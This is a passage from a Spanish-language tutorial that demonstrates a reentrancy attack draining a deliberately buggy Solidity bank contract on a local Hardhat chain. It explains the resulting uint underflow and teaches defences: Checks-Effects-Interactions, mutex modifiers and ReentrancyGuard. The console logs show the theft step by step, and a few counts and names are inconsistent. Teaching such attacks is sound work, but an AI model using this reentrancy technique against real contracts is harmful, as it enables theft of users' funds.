      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
    data: '0x0000000000000000000000000dcd1bf9a1b36ce34237eeafef220932846bcd820000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x884edad9ce6fa2440d8a54cc123490eb96d2768479d49ff9c7366125a9424364'
    ],
    index: 5,
    transactionIndex: 0
  },
  Log {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
    data: '0x0000000000000000000000000dcd1bf9a1b36ce34237eeafef220932846bcd820000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x884edad9ce6fa2440d8a54cc123490eb96d2768479d49ff9c7366125a9424364'
    ],
    index: 6,
    transactionIndex: 0
  },
  Log {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
    data: '0x0000000000000000000000000dcd1bf9a1b36ce34237eeafef220932846bcd820000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x884edad9ce6fa2440d8a54cc123490eb96d2768479d49ff9c7366125a9424364'
    ],
    index: 7,
    transactionIndex: 0
  },
  EventLog {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
    data: '0x000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c000000000000000000000000000000000000000000000000000000000000075300000000000000000000000000000000000000000000000000000000000000003',
    topics: [
      '0x0373e20d9aa8e6b973f940e5dee12c32e948f1f2c143a247d4e3dc8fa2da8d35'
    ],
    index: 8,
    transactionIndex: 0,
    interface: Interface {
      fragments: [Array],
      deploy: [ConstructorFragment],
      fallback: [FallbackFragment],
      receive: true
    },
    fragment: EventFragment {
      type: 'event',
      inputs: [Array],
      name: 'ThiefSteal',
      anonymous: false
    },
    args: Result(3) [
      '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
      30000n,
      3n
    ]
  }
]
```

Como podemos ver, la función `steal` ejecuta la función `withdraw` del contrato `VeryBuggyBank` 4 veces, y cada vez que se ejecuta la función `withdraw` se emite un evento `ThiefTransferReceived`.

Veamos si el robo funcionó:

```javascript
> await ethers.provider.getBalance(thiefAddress)
130000n
> await ethers.provider.getBalance(veryBuggyBankAddress)
20000n
```

Efectivamente, el contrato `Thief` robó 120.000 wei del contrato `VeryBuggyBank` (4 retiros de 30.000 wei), mucho más de lo que contenía su propia cuenta (40.000 wei). Los 80.000 wei de diferencia fueron tomados de los fondos depositados por otros usuarios — en este caso, de la cuenta de `accounts[0]`. Esto ilustra el daño real del ataque: no solo el atacante evade sus propios límites, sino que vacía el dinero de terceros inocentes. Veamos cuánto contiene la cuenta ahora:
  
```javascript
> await veryBuggyBank.balance(thiefAddress)
115792089237316195423570985008687907853269984665640564039457584007913129559936n
```

Como podemos ver, el contrato `Thief` robó todo el dinero del contrato `VeryBuggyBank`, y ahora tiene un balance que es casi el máximo valor que puede tener un número en Solidity. Lo que ocurre es que como quedamos con saldo negativo, y el saldo es de tipo `uint`, el resultado desborda. Como el saldo de la cuenta era 40.000, y retiramos 120.000, el saldo debería ser -80.000, pero como el tipo de dato es `uint`, el resultado es $2^{256} - 80000$, que corresponde al valor mostrado como saldo.

### Por qué se produce el overflow

Los enteros sin signo (`uint`) en Solidity representan números en el rango $[0, 2^{256} - 1]$. La aritmética opera en **módulo $2^{256}$**: cuando el resultado de una resta cae por debajo de cero, en lugar de producir un número negativo, el valor "da la vuelta" y continúa desde el extremo superior del rango.

En este caso, la última operación de decremento en la cuenta del ladrón calcula:

$$40000 - 120000 = -80000 \equiv 2^{256} - 80000 \pmod{2^{256}}$$

que es exactamente el número enorme que vemos. Este comportamiento es análogo a lo que ocurre con los enteros en hardware: una variable de 8 bits sin signo que vale 0 y se decrementa en 1 pasa a valer 255 (el máximo). La diferencia es que en Solidity el tipo `uint` tiene 256 bits, de ahí el valor astronómico.

Este tipo de error se denomina **integer underflow** (desbordamiento por abajo). El caso opuesto, cuando el resultado supera el máximo del tipo y vuelve a cero, se llama **integer overflow** (desbordamiento por arriba). Ambos son instancias del mismo problema: la aritmética modular silenciosa.

### Por qué se agregó protección y cuándo

Antes de Solidity 0.8.0, publicado en **diciembre de 2020**, los tipos enteros no tenían ninguna protección contra desbordamiento. Era responsabilidad del programador usar la biblioteca **SafeMath** de OpenZeppelin, que reemplazaba las operaciones aritméticas por versiones que verificaban el resultado y revertían la transacción en caso de desbordamiento:

```solidity
// Con SafeMath (patrón pre-0.8.0)
using SafeMath for uint256;
accounts[msg.sender].balance = accounts[msg.sender].balance.sub(amount);
```

A partir de **Solidity 0.8.0**, la protección quedó incorporada directamente en el compilador: toda operación aritmética sobre enteros verifica automáticamente si el resultado desborda y, en caso afirmativo, revierte la transacción. Esto hizo que SafeMath dejara de ser necesaria para la mayoría de los casos.

La motivación para incorporarlo al compilador fue eliminar una fuente frecuente de errores: los programadores olvidaban importar o usar SafeMath, y el código parecía correcto pero era vulnerable. Al hacerlo el comportamiento por defecto, el error se convierte en imposible de cometer por omisión.

Si por razones de eficiencia se necesita la aritmética sin verificación (por ejemplo, en contadores donde el desbordamiento es matemáticamente imposible), Solidity 0.8.0 introdujo el bloque `unchecked`:

```solidity
unchecked {
    accounts[msg.sender].balance -= amount; // sin verificación, más barato en gas
}
```

En el contexto de este ejemplo, si el contrato `VeryBuggyBank` se reescribiera con Solidity 0.8.x y sin `unchecked`, el desbordamiento revertería la transacción en lugar de producir el valor gigante que vimos. Sin embargo, eso no resuelve el problema de re-entrada: el atacante aún podría vaciar el banco retirando su saldo legítimo múltiples veces antes de que el balance sea decrementado; simplemente la cuenta del ladrón no quedaría con el valor absurdo.

Este *bug* es el resultado de varios problemas.

Por un lado, al igual que en el ejemplo con `BuggyBank`, no verificamos el valor de retorno de la llamada a `call`. Por otro, decrementamos el balance **después** de hacer la transferencia, lo cual permite que el contrato destinatario viole los controles volviendo a llamar a `withdraw`. Y otro problema es el comportamiento de Solidity al desbordar un `uint`.

Este último problema se soluciona en versiones más nuevas del compilador, que lanzan una excepción cuando se produce un desbordamiento. En la versión 0.5.16, que es la que usamos en este ejemplo, no se lanza una excepción, y el resultado es el que hemos visto.

La solución correcta a este problema es respetar el patrón **Checks-Effects-Interactions (CEI)**: primero validar las condiciones, luego actualizar el estado del contrato y recién al final interactuar con contratos externos. De esta forma, aunque el contrato de destino vuelva a llamar a `withdraw`, el balance ya habrá sido decrementado y el control `enoughFunds` rechazará el intento. Este es el orden que aplica correctamente `BuggyBank`, pero que `VeryBuggyBank` rompe.

Por otra parte, estamos permitiendo que el contrato de destino ejecute demasiadas cosas. Una forma histórica de limitar eso era utilizar `transfer` en lugar de `call`, ya que `transfer` limita el gas disponible para la función de recepción a 2300 gas, impidiendo que pueda volver a llamar a `withdraw`. Sin embargo, esta solución está **en desuso** desde la EIP-1884 (2019), que cambió el precio de ciertas operaciones de la EVM haciendo que el límite de 2300 gas sea insuficiente para algunas operaciones básicas en contratos receptores, pudiendo romper contratos legítimos. La práctica recomendada actualmente es usar `call{value: amount}("")` con retorno verificado, protegiendo contra la re-entrada mediante el patrón CEI o un mutex (`ReentrancyGuard`).

## Protección con mutex

Otra forma de proteger contra la re-entrada es utilizar un **mutex** (exclusión mutua): una variable booleana que se activa al comienzo de la función y se desactiva al final, impidiendo que la función sea invocada nuevamente mientras está en ejecución.

```solidity
contract VeryBuggyBank is BuggyBank {
    bool private locked;

    modifier noReentrant() {
        require(!locked, "reentrant call");
        locked = true;
        _;
        locked = false;
    }

    function withdraw(uint amount) public noReentrant enoughFunds(amount) {
        msg.sender.call.value(amount)("");
        accounts[msg.sender].balance -= amount;
        emit Withdraw(msg.sender, amount);
    }
}
```

Cuando `Thief` llama a `withdraw` y su función `fallback` intenta re-entrar, `locked` ya es `true` y la segunda llamada revierte con "reentrant call". La secuencia es:

1. `Thief` llama `steal` → `withdraw(30_000)`
2. `locked = true`
3. El banco transfiere 30.000 wei → se dispara el `fallback` de `Thief`
4. El `fallback` intenta llamar `withdraw(30_000)` de nuevo
5. `noReentrant` evalúa `locked == true` → **revierte**
6. La llamada original continúa: decrementa balance, emite evento
7. `locked = false`

Nótese que el mutex protege **independientemente del orden** de las operaciones: incluso con el CEI invertido (como en `VeryBuggyBank`), el ataque queda bloqueado.

### Mutex vs CEI

El mutex tiene una ventaja importante sobre el CEI en el caso de **re-entrada cruzada**: si el contrato tiene dos funciones, por ejemplo `withdraw` y `transfer`, y el `fallback` del atacante llama a `transfer` (no a `withdraw`), el patrón CEI en `withdraw` no ofrece ninguna protección. El mutex sí la ofrece, siempre que ambas funciones lo utilicen.

| | CEI | Mutex |
| --- | --- | --- |
| Costo de gas | Sin overhead | Escribe en storage dos veces |
| Re-entrada directa | Protege | Protege |
| Re-entrada cruzada | No protege | Protege |
| Legibilidad | El orden del código es la protección | Explícito mediante modificador |

En la práctica, la recomendación es **aplicar ambos**: CEI como disciplina de diseño, y el mutex como red de seguridad adicional.

### ReentrancyGuard de OpenZeppelin

En lugar de implementar el mutex manualmente, la biblioteca OpenZeppelin provee el contrato `ReentrancyGuard`, que implementa el mismo mecanismo con una optimización de gas: utiliza un `uint256` en lugar de un `bool` para evitar el costo adicional de escribir `0 → 1 → 0` en storage (en la EVM, escribir un valor distinto de cero sobre cero es más caro que modificar un valor no-cero existente).

```solidity
import "@openzeppelin/contracts/utils/ReentrancyGuard.sol";

contract SafeBank is ReentrancyGuard {
    function withdraw(uint amount) public nonReentrant enoughFunds(amount) {
        accounts[msg.sender].balance -= amount;
        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "Transfer failed.");
        emit Withdraw(msg.sender, amount);
    }
}
```

Este ejemplo además incorpora las dos prácticas recomendadas: CEI (balance decrementado antes de la transferencia) y mutex (`nonReentrant`), y utiliza la sintaxis moderna de `call{value: amount}("")` con verificación del valor de retorno.

## El contrato `FixedBank`

El contrato `FixedBank` hereda de `VeryBuggyBank` y agrega el mutex manualmente, manteniendo el CEI invertido adrede para mostrar que el mutex protege **independientemente del orden** de las operaciones:

```solidity
contract FixedBank is VeryBuggyBank {
    bool private locked;

    modifier noReentrant() {
        require(!locked, "reentrant call");
        locked = true;
        _;
        locked = false;
    }

    function withdraw(uint amount) public noReentrant enoughFunds(amount) {
        msg.sender.call.value(amount)("");
        accounts[msg.sender].balance -= amount;
        emit Withdraw(msg.sender, amount);
    }
}
```

Veamos si el ataque de `Thief` funciona contra `FixedBank`. Desplegamos el contrato y repetimos el mismo escenario:

```javascript
> const FixedBank = await ethers.getContractFactory("FixedBank")
undefined
> let fixedBank = await FixedBank.deploy()
undefined
> fixedBankAddress = await fixedBank.getAddress()
'0x...'
```

Depositamos 100.000 wei desde `accounts[0]` y 50.000 wei desde `thief`:

```javascript
> await fixedBank.connect(accounts[0]).deposit({value: 100_000n})
...
> await thief.connect(accounts[1]).deposit(fixedBankAddress, {value: 50_000n})
...
> await ethers.provider.getBalance(fixedBankAddress)
150000n
```

Ahora intentamos el ataque con `steal`:

```javascript
> await thief.steal(fixedBankAddress, 30_000n, 3)
ProviderError: Error: Transaction reverted: reentrant call
```

La transacción revierte completamente. Al intentar la re-entrada, el modificador `noReentrant` detecta que `locked` es `true` y lanza la excepción `"reentrant call"`. Como en Solidity todas las operaciones de una transacción son atómicas, la reversión deshace también el primer retiro: el banco queda exactamente igual que antes del intento.

```javascript
> await ethers.provider.getBalance(fixedBankAddress)
150000n
> await fixedBank.balance(thiefAddress)
50000n
```

El banco conserva todos sus fondos y el balance del ladrón no cambió.

Un retiro legítimo (sin re-entrada) sigue funcionando con normalidad:

```javascript
> await thief.withdraw(fixedBankAddress, 10_000n)
...
> await fixedBank.balance(thiefAddress)
40000n
> await ethers.provider.getBalance(fixedBankAddress)
140000n
```
